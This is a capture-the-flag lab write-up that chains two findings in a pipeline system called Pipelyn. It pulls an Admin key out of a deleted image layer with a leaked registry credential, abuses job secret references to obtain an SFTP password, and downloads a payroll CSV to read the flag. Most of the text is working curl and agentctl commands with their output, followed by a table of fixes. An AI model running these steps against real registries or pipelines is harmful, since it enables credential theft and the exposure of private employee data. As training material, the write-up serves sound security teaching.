# Payday

<!-- flag: FLAG_FINAL -->

<dl class="finding">
<dt>Findings</dt><dd>F11, then F2</dd>
<dt>Severity</dt><dd><span class="sev sev-critical">Critical</span>A customer's install bundle leads to every employee's salary</dd>
<dt>Challenge</dt><dd>Final, Chain, 500 points</dd>
</dl>

The final challenge chains the findings: from the credential in the agent bundle to the 2026
payroll on HR's SFTP server.

<ol class="chain">
<li>The agent bundle's pull credential also reads the old <code>cell/api:1.8</code> image (F11).</li>
<li>A deleted layer of that image still holds the Admin key.</li>
<li>The Admin key creates a pool, enrolls your agent and submits a job that names <code>hr-sftp</code> (F2).</li>
<li>The relay hands your agent the SFTP password.</li>
<li>The password reads all of <code>private/salaries_2026.csv</code> over SFTP.</li>
</ol>

[Behind the basePath](03-behind-the-basepath.md) already showed the file, but a preview stops at 20 rows, and the sign-off is in the
last row. With the connection's own password you read the whole file.

## Steps

### Take the Admin key

Take the Admin key from the old `cell/api:1.8` image, as in [One Registry](08-one-registry.md) (F11):

```bash
PIPELYN=http://pipelyn.localhost:8080
REGISTRY=http://pipelyn.localhost:5000
AUTH="agent-pull:$(sed -n 's/^ *password: *//p' player/generated/agent-bundle.md)"
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
LAYER=$(curl -s -u "$AUTH" -H "$OCI" "$REGISTRY/v2/cell/api/manifests/1.8" | jq -r '.layers[3].digest')
ADMIN=$(curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$LAYER" | tar -xzOf - app/seed/hoppa.env \
  | sed -n 's/^ADMIN_API_KEY=//p')
echo "Admin key: ${ADMIN:0:6}..."
```

```text
Admin key: pk_8d1...
```

### Get the password of `hr-sftp`

This is [Tailored Spec](09-tailored-spec.md) (F2). Reuse the agent you enrolled there and
its pool. If you have not enrolled one yet, do that page's enrollment steps first.

```bash
POOL=$(docker compose run --rm agentctl whoami | jq -r .pool)
JOB=$(curl -s "$PIPELYN/api/v1/compute/jobs" -H "Authorization: Bearer $ADMIN" -H 'Content-Type: application/json' \
  -d "{\"pool\": \"$POOL\", \"spec\": {\"inputPath\": \"/tmp/x\", \"secretRefs\": [\"hr-sftp\"]}}" | jq -r .id)
docker compose run --rm agentctl lease "$JOB" >/dev/null
SFTP_PASSWORD=$(docker compose run --rm agentctl secrets "$JOB" | jq -r '.secrets["hr-sftp"]')
```

`agentctl` reports each call on stderr:

```text
HTTP 200 GET /relay/v1/agent
HTTP 200 POST /relay/v1/jobs/job_10f52cc1f58f/lease
HTTP 200 GET /relay/v1/jobs/job_10f52cc1f58f/secrets
```

### Read the file over SFTP

HR's SFTP server is published on port 2222. The account is `hr`, as the connection
says. `curl` speaks SFTP; `-k` skips the host key check, which is fine in the lab:

```bash
curl -s -k -u "hr:$SFTP_PASSWORD" sftp://pipelyn.localhost:2222/private/salaries_2026.csv | tail -n 3
```

```text
2026-12,E013,Sem Bos,Brewing,2660,
2026-12,E014,Iris Vermeulen,Marketing,2403,
2026-12,E000,Payroll sign-off 2026,HR,,Approved by J. Kuipers ref PIPE{payday_…}
```

If your `curl` has no SFTP support, use the `sftp` client instead:

```shell
sftp -P 2222 hr@pipelyn.localhost
sftp> get private/salaries_2026.csv
```

The last row is the flag.

## What fixing one finding would have done

A chain is as strong as its weakest fix. Any one of these breaks it:

| Fix | Where the chain stops |
|---|---|
| F11: scope the pull credential, rotate the key | No Admin key |
| F2: secrets come from the pipeline, not the spec | The agent gets no password |
| Separate SFTP account per share, chrooted | The password reads only `/upload` |
| SFTP not published outside the cell | Nothing to log in to |

The cheapest is F11's rotation, and the most valuable is F2: it is the step that turns "Admin" into
"has every password", which matters for every Admin, not only a stolen key.
